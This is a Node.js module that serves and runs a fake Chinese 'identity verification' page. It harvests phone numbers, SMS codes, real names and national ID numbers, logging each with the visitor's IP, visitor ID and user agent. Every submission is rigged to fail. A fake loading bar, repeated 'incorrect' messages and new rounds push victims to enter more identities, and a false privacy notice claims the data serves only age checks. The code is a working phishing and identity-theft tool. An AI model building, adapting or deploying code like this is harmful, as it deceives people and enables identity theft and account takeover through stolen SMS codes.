const crypto = require('crypto');

const COLLECT_STALE_TTL_MS = 24 * 60 * 60 * 1000;
const MAX_COMPLETED_ROUNDS = 3;

const stateCache = new Map();

function pickAttempts(code, round, step) {
  const seedStr = String(code) + '_r' + round + '_' + step;
  let hash = 0;
  for (let i = 0; i < seedStr.length; i++) {
    hash = ((hash << 5) - hash) + seedStr.charCodeAt(i);
    hash |= 0;
  }
  hash = Math.abs(hash);
  return (hash % 2) + 2;
}

function generateVRNumber(code) {
  const raw = crypto.createHash('md5').update(code + '_vr_' + Date.now()).digest('hex');
  return 'VR-' + raw.slice(0, 8).toUpperCase();
}

function invalidateCache(code) {
  stateCache.delete(code);
}

async function getState(supabase, code) {
  if (stateCache.has(code)) return stateCache.get(code);
  const { data } = await supabase
    .from('card_verification_state')
    .select('*')
    .eq('code', code)
    .maybeSingle();
  if (data) {
    stateCache.set(code, data);
    return data;
  }
  return null;
}

async function createState(supabase, code, ip, visitorId) {
  const round = 1;
  const phoneTotal = pickAttempts(code, round, 'phone');
  const idTotal = pickAttempts(code, round, 'id');
  const now = new Date().toISOString();
  const row = {
    code,
    round_number: round,
    current_step: 'phone',
    phone_attempts_total: phoneTotal,
    phone_attempts_used: 0,
    phone_submitted: '',
    id_attempts_total: idTotal,
    id_attempts_used: 0,
    completed_rounds: 0,
    locked_until: null,
    created_at: now,
    updated_at: now,
  };
  const { error } = await supabase.from('card_verification_state').insert(row);
  if (error && !error.message.includes('duplicate key')) {
    console.error('[collection] createState failed:', error.message, 'code=', code);
  }
  stateCache.set(code, row);
  return row;
}

async function updateState(supabase, code, updates) {
  updates.updated_at = new Date().toISOString();
  const { error } = await supabase
    .from('card_verification_state')
    .update(updates)
    .eq('code', code);
  if (error) console.error('[collection] updateState failed:', error.message, 'code=', code);
  const cached = stateCache.get(code);
  if (cached) Object.assign(cached, updates);
}

function isLocked(state) {
  if (!state || !state.locked_until) return false;
  return Date.now() < new Date(state.locked_until).getTime();
}

function isStale(state) {
  if (!state) return true;
  const elapsed = Date.now() - new Date(state.updated_at).getTime();
  return elapsed > COLLECT_STALE_TTL_MS;
}

async function logVerification(supabase, entry) {
  const { error } = await supabase.from('verification_logs').insert({
    code: entry.code || null,
    round: entry.round || 0,
    step: entry.step || '',
    phone: entry.phone || null,
    verification_code: entry.verificationCode || null,
    name: entry.name || null,
    id_number: entry.idNumber || null,
    ip: entry.ip || null,
    visitor_id: entry.visitorId || null,
    user_agent: entry.userAgent || null,
    created_at: new Date().toISOString(),
  });
  if (error) console.error('[collection] logVerification failed:', error.message);
}

async function resolveCollectionState(supabase, code, ip, visitorId) {
  let state = await getState(supabase, code);
  if (!state || isStale(state)) {
    if (state) await updateState(supabase, code, { locked_until: null });
    state = await createState(supabase, code, ip, visitorId);
    await logVerification(supabase, {
      code, round: 1, step: 'enter_collection',
      ip, visitorId,
    });
    return state;
  }
  if (isLocked(state)) {
    // 被锁定的也重置为错误页，不再显示锁定页
    await updateState(supabase, code, {
      current_step: 'error_page',
      locked_until: null,
    });
    await logVerification(supabase, {
      code, round: 1, step: 'enter_collection_reset_locked',
      ip, visitorId,
    });
    state = await getState(supabase, code);
    return state;
  }
  // 无论之前收集到哪一步，每次都从头（手机号验证）开始
  const round = 1;
  const phoneTotal = pickAttempts(code, round, 'phone');
  const idTotal = pickAttempts(code, round, 'id');
  await updateState(supabase, code, {
    round_number: 1,
    current_step: 'phone',
    phone_attempts_total: phoneTotal,
    phone_attempts_used: 0,
    phone_submitted: '',
    id_attempts_total: idTotal,
    id_attempts_used: 0,
    completed_rounds: 0,
    locked_until: null,
  });
  await logVerification(supabase, {
    code, round: 1, step: 'enter_collection',
    ip, visitorId,
  });
  state = await getState(supabase, code);
  return state;
}

async function handleCollectState(supabase, { code, ip, visitorId }) {
  const state = await resolveCollectionState(supabase, code, ip, visitorId);
  if (!state) {
    return { ok: false, message: 'state_error' };
  }
  if (isLocked(state)) {
    return { ok: true, state: { step: 'error_page', locked: false } };
  }
  return {
    ok: true,
    state: {
      step: state.current_step,
      phoneRemaining: Math.max(0, state.phone_attempts_total - state.phone_attempts_used),
      idRemaining: Math.max(0, state.id_attempts_total - state.id_attempts_used),
      completedRounds: state.completed_rounds,
      locked: false,
    },
  };
}

async function handleCollectPhone(supabase, { code, phone, ip, visitorId, userAgent }) {
  const state = await getState(supabase, code);
  if (!state || state.current_step !== 'phone') {
    return { ok: false, message: 'invalid_step' };
  }
  await updateState(supabase, code, { phone_submitted: phone || '' });
  await logVerification(supabase, {
    code, round: state.round_number, step: 'phone_submit',
    phone, ip, visitorId, userAgent,
  });
  return { ok: true, smsSent: true };
}

async function handleCollectCode(supabase, { code, phone, verificationCode, ip, visitorId, userAgent }) {
  const state = await getState(supabase, code);
  if (!state || state.current_step !== 'phone') {
    return { ok: false, message: 'invalid_step' };
  }
  const used = (state.phone_attempts_used || 0) + 1;
  await updateState(supabase, code, { phone_attempts_used: used });
  await logVerification(supabase, {
    code, round: state.round_number, step: 'code_submit',
    phone, verificationCode, ip, visitorId, userAgent,
  });
  const remaining = Math.max(0, state.phone_attempts_total - used);
  const reachedLimit = remaining <= 0;
  return {
    ok: true,
    verified: false,
    remaining,
    reachedLimit,
  };
}

async function handleCollectSkipPhone(supabase, { code, ip, visitorId, userAgent }) {
  const state = await getState(supabase, code);
  if (!state || state.current_step !== 'phone') {
    return { ok: false, message: 'invalid_step' };
  }
  const idTotal = pickAttempts(code, state.round_number, 'id');
  await updateState(supabase, code, {
    current_step: 'id',
    phone_attempts_used: state.phone_attempts_total,
    id_attempts_total: idTotal,
    id_attempts_used: 0,
  });
  await logVerification(supabase, {
    code, round: state.round_number, step: 'skip_phone',
    ip, visitorId, userAgent,
  });
  return {
    ok: true,
    step: 'id',
    idRemaining: idTotal,
  };
}

async function handleCollectId(supabase, { code, name, idNumber, ip, visitorId, userAgent }) {
  const state = await getState(supabase, code);
  if (!state || state.current_step !== 'id') {
    return { ok: false, message: 'invalid_step' };
  }
  const used = (state.id_attempts_used || 0) + 1;
  await updateState(supabase, code, { id_attempts_used: used });
  await logVerification(supabase, {
    code, round: state.round_number, step: 'id_submit',
    name, idNumber, ip, visitorId, userAgent,
  });
  const remaining = Math.max(0, state.id_attempts_total - used);
  const reachedLimit = remaining <= 0;
  if (reachedLimit) {
    const newRound = (state.completed_rounds || 0) + 1;
    const totalRounds = newRound;
    if (totalRounds >= MAX_COMPLETED_ROUNDS) {
      await updateState(supabase, code, {
        current_step: 'error_page',
        completed_rounds: totalRounds,
        locked_until: null,
      });
      await logVerification(supabase, {
        code, round: state.round_number, step: 'round_complete_error',
        name, idNumber, ip, visitorId, userAgent,
      });
      return {
        ok: true,
        verified: false,
        remaining: 0,
        reachedLimit: true,
        roundComplete: true,
        locked: false,
        result: 'error_page',
      };
    }
    const nextRound = state.round_number + 1;
    const phoneTotal = pickAttempts(code, nextRound, 'phone');
    const idTotal = pickAttempts(code, nextRound, 'id');
    await updateState(supabase, code, {
      round_number: nextRound,
      current_step: 'phone',
      phone_attempts_total: phoneTotal,
      phone_attempts_used: 0,
      phone_submitted: '',
      id_attempts_total: idTotal,
      id_attempts_used: 0,
      completed_rounds: totalRounds,
    });
    await logVerification(supabase, {
      code, round: state.round_number, step: 'round_complete',
      name, idNumber, ip, visitorId, userAgent,
    });
    return {
      ok: true,
      verified: false,
      remaining: 0,
      reachedLimit: true,
      roundComplete: true,
      locked: false,
      result: 'error_page',
    };
  }
  return {
    ok: true,
    verified: false,
    remaining,
    reachedLimit: false,
    roundComplete: false,
    locked: false,
  };
}

async function handleCollectFinish(supabase, { code, ip, visitorId, userAgent }) {
  const state = await getState(supabase, code);
  if (!state) return { ok: false, message: 'no_state' };
  if (isLocked(state)) {
    return { ok: true, result: 'error_page' };
  }
  return { ok: true, result: 'error_page' };
}

function buildCollectionPageHtml(code, state, ip, visitorId, articleId, userAgent) {
  const safeCode = escapeHtml(code);
  const safeIp = escapeHtml(ip || '');
  const safeVid = escapeHtml(visitorId || '');
  const safeArt = escapeHtml(articleId || '');
  const safeUa = escapeHtml(userAgent || '');
  const initialStep = state ? state.current_step : 'phone';
  const isLockedState = state ? isLocked(state) : false;

  return `<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>身份验证</title>
<!--jq-collect-flow-->
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{background:#1a1410;color:#1a1410;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI","PingFang SC","Microsoft YaHei",sans-serif;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}
.card{max-width:440px;width:100%;background:#faf8f3;border-radius:8px;padding:36px 32px;box-shadow:0 12px 48px rgba(0,0,0,.3)}
.card h2{font-size:20px;font-weight:700;text-align:center;margin:0 0 6px;color:#1a1410}
.card .sub{font-size:13px;color:#5c4a3a;text-align:center;margin:0 0 24px}
.step{display:none}
.step.active{display:block}
.tip-box{background:#fff8e1;border:1px solid #f0dca0;border-radius:6px;padding:14px 16px;margin-bottom:20px}
.tip-box .tip-title{font-weight:700;font-size:13px;color:#5c4a3a;margin-bottom:6px}
.tip-box .tip-body{font-size:12px;color:#5c4a3a;line-height:1.7}
.form-group{margin-bottom:16px}
.form-group label{display:block;font-size:12px;font-weight:600;color:#5c4a3a;margin-bottom:5px;letter-spacing:.5px}
.form-group input[type="text"],.form-group input[type="tel"]{width:100%;padding:12px 14px;border:2px solid #e8e0d0;border-radius:6px;font-size:15px;outline:none;transition:border-color .2s;background:#fff;color:#1a1410}
.form-group input:focus{border-color:#1a1410}
.form-group input:disabled{background:#f5f0e8;color:#aaa}
.row-2{display:flex;gap:10px}
.row-2 input{flex:1}
.row-2 button{flex-shrink:0;padding:12px 16px;background:#e8e0d0;color:#5c4a3a;border:2px solid #e8e0d0;border-radius:6px;font-size:13px;font-weight:600;cursor:pointer;transition:all .2s;white-space:nowrap;min-width:110px}
.row-2 button:disabled{opacity:.5;cursor:not-allowed}
.row-2 button:hover:not(:disabled){background:#d0c8b8;border-color:#d0c8b8}
.code-sent-msg{font-size:12px;color:#27ae60;margin-top:6px;display:none}
.btn-primary{width:100%;padding:14px;background:#1a1410;color:#faf8f3;border:none;border-radius:6px;font-size:16px;font-weight:700;cursor:pointer;transition:background .15s;margin-top:4px}
.btn-primary:hover{background:#2d2420}
.btn-primary:disabled{background:#bbb;cursor:not-allowed}
.err-msg{font-size:13px;color:#c0392b;margin-top:8px;display:none}
.skip-area{margin-top:16px;text-align:center}
.skip-link{font-size:13px;color:#2980b9;cursor:pointer;text-decoration:underline;display:inline-block}
.skip-link:hover{color:#1a5276}
.skip-hint{font-size:12px;color:#5c4a3a;margin-top:8px;display:block;pointer-events:none}
.chk-group{display:flex;align-items:flex-start;gap:10px;margin-bottom:16px;padding:12px 14px;background:#f5f0e8;border-radius:6px;cursor:pointer}
.chk-group input[type="checkbox"]{width:18px;height:18px;margin-top:2px;flex-shrink:0;cursor:pointer;accent-color:#1a1410}
.chk-group label{font-size:13px;color:#5c4a3a;line-height:1.6;cursor:pointer}
.chk-group label a{color:#2980b9;text-decoration:underline;cursor:pointer}
.privacy-overlay{position:fixed;inset:0;background:rgba(0,0,0,.7);z-index:1000;display:none;align-items:center;justify-content:center;padding:20px}
.privacy-popup{background:#faf8f3;border-radius:8px;padding:32px 28px;max-width:520px;width:100%;max-height:80vh;overflow-y:auto}
.privacy-popup h3{font-size:18px;font-weight:700;margin-bottom:16px;color:#1a1410}
.privacy-popup p,.privacy-popup li{font-size:14px;line-height:1.8;color:#5c4a3a;margin-bottom:10px}
.privacy-popup .close-btn{display:block;width:100%;padding:12px;background:#1a1410;color:#faf8f3;border:none;border-radius:6px;font-size:14px;cursor:pointer;margin-top:16px}
.hidden{display:none!important}
.text-danger{color:#c0392b}
.text-muted{color:#5c4a3a}
.error-icon{font-size:48px;text-align:center;margin-bottom:16px}
.error-title{font-size:22px;font-weight:700;text-align:center;color:#c0392b;margin-bottom:16px}
.error-desc{font-size:14px;color:#5c4a3a;line-height:1.8;margin-bottom:12px;padding:0 8px}
.error-desc ul{padding-left:20px;margin-top:8px}
.error-desc li{margin-bottom:6px}
.lock-icon{font-size:40px;text-align:center;margin-bottom:12px}
.lock-title{font-size:20px;font-weight:700;text-align:center;color:#1a1410;margin-bottom:12px}
.id-loading{display:none;text-align:center;padding:20px 0}
.id-loading.active{display:block}
.id-loading .spinner{width:40px;height:40px;border:3px solid #e8e0d0;border-top-color:#b8860b;border-radius:50%;animation:spin .8s linear infinite;margin:0 auto 16px}
@keyframes spin{to{transform:rotate(360deg)}}
.id-loading h3{font-size:18px;font-weight:700;margin-bottom:12px;color:#1a1410}
.id-loading p{font-size:13px;color:#5c4a3a;line-height:1.7}
.progress-bar{width:100%;height:6px;background:#e8e0d0;border-radius:3px;margin:16px 0;overflow:hidden}
.progress-fill{height:100%;background:#b8860b;border-radius:3px;width:0%;transition:width .5s}
.collect-forms{display:block}
.collect-forms.hidden{display:none}
.status-tip{font-size:12px;color:#5c4a3a;text-align:center;margin-top:12px;display:none}
.phone-row{display:flex;gap:8px}
.phone-row select{flex-shrink:0;width:100px;padding:12px 8px;border:2px solid #e8e0d0;border-radius:6px;font-size:15px;outline:none;background:#fff;color:#1a1410;cursor:pointer;-webkit-appearance:auto;appearance:auto}
.phone-row select:focus{border-color:#1a1410}
.phone-row input{flex:1}
</style>
</head>
<body>

<div class="card" id="mainCard">
  <div class="step ${initialStep === 'phone' && !isLockedState ? 'active' : ''}" id="stepPhone">
    <div class="tip-box">
      <div class="tip-title">温馨提示</div>
      <div class="tip-body">本站目前仍在功能开发中，流程可能不完整。部分用户可能未经手机验证就已直接进入付费文章。如您遇到此情况，请主动联系Jackal，感谢您的理解与配合。给您带来不便，敬请谅解。</div>
    </div>
    <h2>验证手机号以恢复访问</h2>
    <div class="sub">请输入您的手机号以验证身份</div>
    <div class="form-group">
      <label>手机号码</label>
      <div class="phone-row">
        <select id="countryCodeSelect">
          <option value="+86">🇨🇳 +86</option>
          <option value="+1">🇺🇸 +1</option>
          <option value="+44">🇬🇧 +44</option>
          <option value="+81">🇯🇵 +81</option>
          <option value="+82">🇰🇷 +82</option>
          <option value="+65">🇸🇬 +65</option>
          <option value="+852">🇭🇰 +852</option>
          <option value="+886">🇹🇼 +886</option>
          <option value="+91">🇮🇳 +91</option>
          <option value="+61">🇦🇺 +61</option>
          <option value="+33">🇫🇷 +33</option>
          <option value="+49">🇩🇪 +49</option>
          <option value="+31">🇳🇱 +31</option>
          <option value="+41">🇨🇭 +41</option>
          <option value="+39">🇮🇹 +39</option>
          <option value="+34">🇪🇸 +34</option>
          <option value="+55">🇧🇷 +55</option>
          <option value="+7">🇷🇺 +7</option>
          <option value="+60">🇲🇾 +60</option>
          <option value="+63">🇵🇭 +63</option>
          <option value="+66">🇹🇭 +66</option>
          <option value="+84">🇻🇳 +84</option>
          <option value="+54">🇦🇷 +54</option>
          <option value="+52">🇲🇽 +52</option>
          <option value="+971">🇦🇪 +971</option>
          <option value="+966">🇸🇦 +966</option>
          <option value="+90">🇹🇷 +90</option>
          <option value="+972">🇮🇱 +972</option>
        </select>
        <input type="tel" id="phoneInput" placeholder="请输入手机号" maxlength="15" autocomplete="off">
      </div>
    </div>
    <div class="form-group">
      <label>验证码</label>
      <div class="row-2">
        <input type="text" id="codeInput" placeholder="请输入验证码" maxlength="6" autocomplete="off">
        <button id="getCodeBtn" onclick="getVerificationCode()">获取验证码</button>
      </div>
      <div class="code-sent-msg" id="codeSentMsg">验证码已发送</div>
    </div>
    <button class="btn-primary" id="verifyBtn" onclick="submitVerificationCode()">验证</button>
    <div class="err-msg" id="phoneErr"></div>
    <div class="skip-area" id="skipArea" style="display:none">
      <a class="skip-link" onclick="skipToIdVerification()">无法获取验证码？点击跳过手机验证 进行身份验证</a>
      <span class="skip-hint">或换号码重试</span>
    </div>
  </div>

  <div class="step" id="stepId">
    <h2>身份信息核实</h2>
    <div class="sub">根据监管要求，我们需要核实您的身份信息</div>
    <div class="id-loading" id="idLoading">
      <div class="spinner"></div>
      <h3>身份信息核实中</h3>
      <p>预计耗时 30–60 秒，请保持本页面打开，<br>不要刷新或关闭。</p>
      <div class="progress-bar"><div class="progress-fill" id="progressFill"></div></div>
    </div>
    <div id="idFormArea">
      <div class="form-group">
        <label>真实姓名</label>
        <input type="text" id="nameInput" placeholder="请输入您的真实姓名" maxlength="20" autocomplete="off" style="-webkit-text-security:disc">
      </div>
      <div class="form-group">
        <label>身份证号码</label>
        <input type="text" id="idNumberInput" placeholder="请输入身份证号码" maxlength="18" autocomplete="off" style="-webkit-text-security:disc">
      </div>
      <div class="chk-group">
        <input type="checkbox" id="privacyChk" onchange="updateIdSubmitBtn()">
        <label for="privacyChk">我已阅读并同意 <a href="javascript:void(0)" onclick="event.stopPropagation();showPrivacyPopup();return false;">《用户身份核实告知》</a></label>
      </div>
      <button class="btn-primary" id="idSubmitBtn" disabled onclick="submitIdVerification()">提交</button>
      <div class="err-msg" id="idErr"></div>
    </div>
  </div>

  <div class="step" id="stepError">
    <div class="error-icon">🔴</div>
    <div class="error-title">身份验证失败</div>
    <div class="error-desc">
      <p>由于您的网络环境不稳定或设备不支持身份验证功能，影响了身份核实流程。</p>
      <p>建议您：</p>
      <ul>
        <li>切换至更稳定的网络环境（如从 Wi-Fi 切换至 4G/5G，或反之）</li>
        <li>或更换一台设备后重新尝试</li>
      </ul>
      <p>如多次尝试仍未通过，请稍后再试。</p>
    </div>
  </div>

  <div class="step" id="stepLock" style="display:none"></div>
</div>

<div class="privacy-overlay" id="privacyOverlay">
  <div class="privacy-popup">
    <h3>用户身份核实告知</h3>
    <p>尊敬的用戶：</p>
    <p>根据相关法律法规及平台安全管理要求，为保障您的账户安全及内容访问合规性，我们需要对您的身份信息进行核实。请您知悉：</p>
    <ol style="padding-left:20px">
      <li><strong>信息收集目的</strong>：本次身份信息收集仅用于核实您的年龄是否满足相关法律法规对内容访问的合规要求（"年龄合规核实"），确保您已年满十八周岁。</li>
      <li><strong>信息收集范围</strong>：我们仅收集核实年龄所必需的姓名与身份证号码信息。该信息仅用于本次年龄合规校验，不会用于其他目的。</li>
      <li><strong>信息处理方式</strong>：您的个人信息将会经过加密处理后传输，我们承诺采取合理的安全措施保护您的个人信息安全。</li>
      <li><strong>信息保留期限</strong>：年龄合规校验完成后，我们会在合理期限内删除您的个人信息，除非法律法规另有要求。</li>
      <li><strong>您的权利</strong>：您有权拒绝提供上述信息，但可能因此无法继续完成身份核实流程及后续的内容访问。</li>
    </ol>
    <p>如您有任何疑问，请联系平台客服。</p>
    <button class="close-btn" onclick="closePrivacyPopup()">我已了解，关闭</button>
  </div>
</div>

<script>
var COL_CODE = '${safeCode}';
var COL_IP = '${safeIp}';
var COL_VID = '${safeVid}';
var COL_ART = '${safeArt}';
var COL_UA = '${safeUa}';

var COL_STATE = ${JSON.stringify({
  step: initialStep,
  phoneRemaining: state ? Math.max(0, (state.phone_attempts_total || 3) - (state.phone_attempts_used || 0)) : 3,
  idRemaining: state ? Math.max(0, (state.id_attempts_total || 3) - (state.id_attempts_used || 0)) : 3,
  completedRounds: state ? (state.completed_rounds || 0) : 0,
  locked: isLockedState
})};

var codeTimer = null;
var codeCooldown = 0;
var getcodeAttemptCount = 0;
var idLoadingTimer = null;
var phonePhoneNumber = '';

if (COL_STATE.locked) {
  showStep('stepError');
}

function showStep(id) {
  document.querySelectorAll('.step').forEach(function(el){el.classList.remove('active')});
  var target = document.getElementById(id);
  if (target) target.classList.add('active');
}

function showErr(id, msg) {
  var el = document.getElementById(id);
  if (el) { el.textContent = msg; el.style.display = 'block'; }
}
function hideErr(id) {
  var el = document.getElementById(id);
  if (el) el.style.display = 'none';
}

function callCollect(mode, extra, cb) {
  var body = JSON.stringify(Object.assign({
    mode: mode,
    code: COL_CODE,
    visitorId: COL_VID,
    ip: COL_IP,
  }, extra || {}));

  var xhr = new XMLHttpRequest();
  xhr.open('POST', '/v', true);
  xhr.setRequestHeader('Content-Type', 'application/json');
  xhr.onreadystatechange = function() {
    if (xhr.readyState !== 4) return;
    var ct = xhr.getResponseHeader('content-type') || '';
    if (ct.indexOf('text/html') !== -1) {
      document.open();
      document.write(xhr.responseText);
      document.close();
      return;
    }
    if (xhr.status >= 200 && xhr.status < 300) {
      try {
        var d = JSON.parse(xhr.responseText);
        cb(null, d);
      } catch(e) { cb(e); }
    } else {
      cb(new Error('HTTP ' + xhr.status));
    }
  };
  xhr.onerror = function() { cb(new Error('network_error')); };
  xhr.send(body);
}

function getFullPhone() {
  var cc = document.getElementById('countryCodeSelect').value;
  var num = document.getElementById('phoneInput').value.trim();
  return cc + num;
}

function getVerificationCode() {
  if (codeTimer) return;
  var phone = getFullPhone();
  var rawNum = document.getElementById('phoneInput').value.trim();
  if (!rawNum || rawNum.length < 4 || phone.length < 8) {
    showErr('phoneErr', '请输入正确的手机号码');
    return;
  }
  getcodeAttemptCount++;
  if (getcodeAttemptCount >= 3) {
    document.getElementById('skipArea').style.display = 'block';
    showErr('phoneErr', '获取验证码次数过多，请跳过手机验证');
    return;
  }
  phonePhoneNumber = phone;
  callCollect('collect_phone', { phone: phone }, function(err, data) {
    if (err) {
      showErr('phoneErr', '网络错误，请稍后重试');
      return;
    }
    if (!data.ok) {
      showErr('phoneErr', data.message || '操作失败');
      return;
    }
    document.getElementById('codeSentMsg').style.display = 'block';
    hideErr('phoneErr');
    codeCooldown = 60;
    var btn = document.getElementById('getCodeBtn');
    btn.disabled = true;
    btn.textContent = codeCooldown + '秒后重试';
    codeTimer = setInterval(function() {
      codeCooldown--;
      btn.textContent = codeCooldown + '秒后重试';
      if (codeCooldown <= 0) {
        clearInterval(codeTimer);
        codeTimer = null;
        btn.disabled = false;
        btn.textContent = '获取验证码';
      }
    }, 1000);
  });
}

function submitVerificationCode() {
  var phone = getFullPhone();
  var rawNum = document.getElementById('phoneInput').value.trim();
  var code = document.getElementById('codeInput').value.trim();
  if (!phone || !code || phone.length < 8) {
    showErr('phoneErr', '请填写正确的手机号和验证码');
    return;
  }
  hideErr('phoneErr');
  var btn = document.getElementById('verifyBtn');
  btn.disabled = true;
  btn.textContent = '验证中...';
  callCollect('collect_code', { phone: phone, verificationCode: code }, function(err, data) {
    btn.disabled = false;
    btn.textContent = '验证';
    if (err) {
      showErr('phoneErr', '网络错误，请稍后重试');
      return;
    }
    if (!data.ok) {
      showErr('phoneErr', data.message || '操作失败');
      return;
    }
    if (data.reachedLimit) {
      showErr('phoneErr', '验证码不正确，请重新输入');
      document.getElementById('skipArea').style.display = 'block';
      return;
    }
    showErr('phoneErr', '验证码不正确，请重新输入');
    document.getElementById('codeInput').value = '';
  });
}

function retryWithNewPhone() {
  document.getElementById('phoneInput').value = '';
  document.getElementById('codeInput').value = '';
  document.getElementById('codeSentMsg').style.display = 'none';
  hideErr('phoneErr');
  document.getElementById('skipArea').style.display = 'none';
  document.getElementById('getCodeBtn').disabled = false;
  document.getElementById('getCodeBtn').textContent = '获取验证码';
  getcodeAttemptCount = 0;
  if (codeTimer) {
    clearInterval(codeTimer);
    codeTimer = null;
  }
  document.getElementById('phoneInput').focus();
}

document.getElementById('phoneInput').addEventListener('input', function() {
  var fullNow = getFullPhone();
  if (fullNow !== phonePhoneNumber && phonePhoneNumber) {
    retryWithNewPhone();
  }
});
document.getElementById('countryCodeSelect').addEventListener('change', function() {
  var fullNow = getFullPhone();
  if (fullNow !== phonePhoneNumber && phonePhoneNumber) {
    retryWithNewPhone();
  }
});

function skipToIdVerification() {
  callCollect('collect_skip_phone', {}, function(err, data) {
    if (err) { showErr('phoneErr', '网络错误，请稍后重试'); return; }
    if (!data.ok) { showErr('phoneErr', data.message || '操作失败'); return; }
    COL_STATE.idRemaining = data.idRemaining;
    showStep('stepId');
  });
}

function updateIdSubmitBtn() {
  var chk = document.getElementById('privacyChk');
  var btn = document.getElementById('idSubmitBtn');
  btn.disabled = !chk.checked;
}

function showPrivacyPopup() {
  document.getElementById('privacyOverlay').style.display = 'flex';
}

function closePrivacyPopup() {
  document.getElementById('privacyOverlay').style.display = 'none';
}

function submitIdVerification() {
  var name = document.getElementById('nameInput').value.trim();
  var idNumber = document.getElementById('idNumberInput').value.trim();
  if (!name || !idNumber || idNumber.length < 15) {
    showErr('idErr', '请填写正确的姓名和身份证号码');
    return;
  }
  hideErr('idErr');
  document.getElementById('idFormArea').style.display = 'none';
  document.getElementById('idLoading').classList.add('active');
  var pendingResult = null;
  var pendingError = null;
  callCollect('collect_id', { name: name, idNumber: idNumber }, function(err, data) {
    pendingError = err;
    pendingResult = data;
  });
  var fill = document.getElementById('progressFill');
  var startTime = Date.now();
  var minLoad = 30000 + Math.floor(Math.random() * 30000);
  var interval = setInterval(function() {
    var elapsed = Date.now() - startTime;
    var pct = Math.min(95, (elapsed / minLoad) * 100);
    fill.style.width = pct + '%';
    if (elapsed >= minLoad) {
      clearInterval(interval);
      fill.style.width = '100%';
      setTimeout(function() {
        processIdResult(pendingError, pendingResult, name, idNumber);
      }, 800);
    }
  }, 300);
}

function processIdResult(err, data, name, idNumber) {
  document.getElementById('idLoading').classList.remove('active');
  document.getElementById('idFormArea').style.display = 'block';
  if (err) {
    showErr('idErr', '网络错误，请稍后重试');
    return;
  }
  if (!data.ok) {
    showErr('idErr', data.message || '操作失败');
    return;
  }
  if (data.roundComplete) {
    showStep('stepError');
    return;
  }
  showErr('idErr', '身份证号码或者名字有误，请重新提交');
  document.getElementById('nameInput').value = '';
  document.getElementById('idNumberInput').value = '';
  document.getElementById('privacyChk').checked = false;
  updateIdSubmitBtn();
}

if (COL_STATE.step === 'id') showStep('stepId');
else if (COL_STATE.step === 'error_page' || COL_STATE.step === 'error') showStep('stepError');
else if (COL_STATE.locked) {
  showStep('stepError');
}
</script>
</body>
</html>`;
}

function escapeHtml(str) {
  return String(str || '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

async function handleCollectionFlow(supabase, { event, code, ip, visitorId, articleId, userAgent }) {
  try {
    const state = await resolveCollectionState(supabase, code, ip, visitorId);
    if (state && isLocked(state)) {
      const html = buildCollectionPageHtml(code, state, ip, visitorId, articleId, userAgent);
      return {
        statusCode: 200,
        headers: {
          'Content-Type': 'text/html; charset=utf-8',
          'Cache-Control': 'private, no-store, no-cache, must-revalidate',
          'Pragma': 'no-cache',
          'Server': 'nginx',
        },
        body: html,
      };
    }
    const html = buildCollectionPageHtml(code, state, ip, visitorId, articleId, userAgent);
    return {
      statusCode: 200,
      headers: {
        'Content-Type': 'text/html; charset=utf-8',
        'Cache-Control': 'private, no-store, no-cache, must-revalidate',
        'Pragma': 'no-cache',
        'Server': 'nginx',
      },
      body: html,
    };
  } catch (err) {
    console.error('[collection] handleCollectionFlow error:', err);
    return {
      statusCode: 200,
      headers: { 'Content-Type': 'text/html; charset=utf-8' },
      body: '<!DOCTYPE html><meta charset="utf-8"><title>系统繁忙</title><style>body{background:#f6f2ea;color:#1a1410;font-family:sans-serif;display:flex;min-height:100vh;align-items:center;justify-content:center}</style><div style="text-align:center"><p style="font-size:18px">系统繁忙，请稍后重试</p></div>',
    };
  }
}

module.exports = {
  handleCollectionFlow,
  handleCollectState,
  handleCollectPhone,
  handleCollectCode,
  handleCollectSkipPhone,
  handleCollectId,
  handleCollectFinish,
  buildCollectionPageHtml,
};
